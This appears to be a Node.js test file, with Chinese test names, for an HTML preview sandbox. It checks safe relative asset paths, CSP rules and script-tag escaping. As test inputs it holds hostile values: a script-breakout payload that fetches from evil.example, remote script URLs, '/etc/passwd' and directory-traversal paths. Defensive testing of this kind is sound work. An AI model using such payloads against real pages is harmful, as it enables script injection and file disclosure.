import test from "node:test";
import assert from "node:assert/strict";
import {
  buildInteractivePreviewHtml,
  isSafeRelativeAssetRef,
  INTERACTIVE_PREVIEW_CSP,
  STATIC_PREVIEW_CSP,
} from "../src/rescue/htmlSandbox.ts";

test("本地相对 .js/.css 路径白名单：拒绝绝对 URL、盘符、反斜杠和目录穿越", () => {
  assert.equal(isSafeRelativeAssetRef("style.css"), true);
  assert.equal(isSafeRelativeAssetRef("./js/app.js?v=1"), true);
  assert.equal(isSafeRelativeAssetRef("assets/lib/app.js"), true);
  assert.equal(isSafeRelativeAssetRef("https://evil.example/x.js"), false);
  assert.equal(isSafeRelativeAssetRef("//evil.example/x.js"), false);
  assert.equal(isSafeRelativeAssetRef("/etc/passwd"), false);
  assert.equal(isSafeRelativeAssetRef("C:\\x.js"), false);
  assert.equal(isSafeRelativeAssetRef("../outside.js"), false);
  assert.equal(isSafeRelativeAssetRef("a/../../outside.js"), false);
});

test("CSP 策略禁网且静态档禁脚本、交互档不携带同源凭据权限", () => {
  assert.ok(STATIC_PREVIEW_CSP.includes("script-src 'none'"));
  assert.ok(STATIC_PREVIEW_CSP.includes("connect-src 'none'"));
  assert.ok(INTERACTIVE_PREVIEW_CSP.includes("connect-src 'none'"));
});

test("交互档 bootstrap 把 CSP meta 注入 document.write 的新文档 head，且模型 HTML 不能逃逸脚本块", () => {
  const hostile = '</script><script>fetch("https://evil.example/x")</script>';
  const html = buildInteractivePreviewHtml(hostile, []);
  // JSON 数据块里的 </script 必须被转义；完整闭合 script 标签只能是我们自己输出的一对。
  const closeTags = html.match(/<\/script>/g) ?? [];
  assert.equal(closeTags.length, 2, html.slice(0, 400));
  assert.ok(html.includes("parsed.head.prepend(m)"));
  assert.ok(html.includes("m.setAttribute('content',b.csp)"));
  assert.ok(html.includes("document.write('<!doctype html>'+parsed.documentElement.outerHTML)"));
  assert.ok(html.includes("http-equiv=\"Content-Security-Policy\""));
});
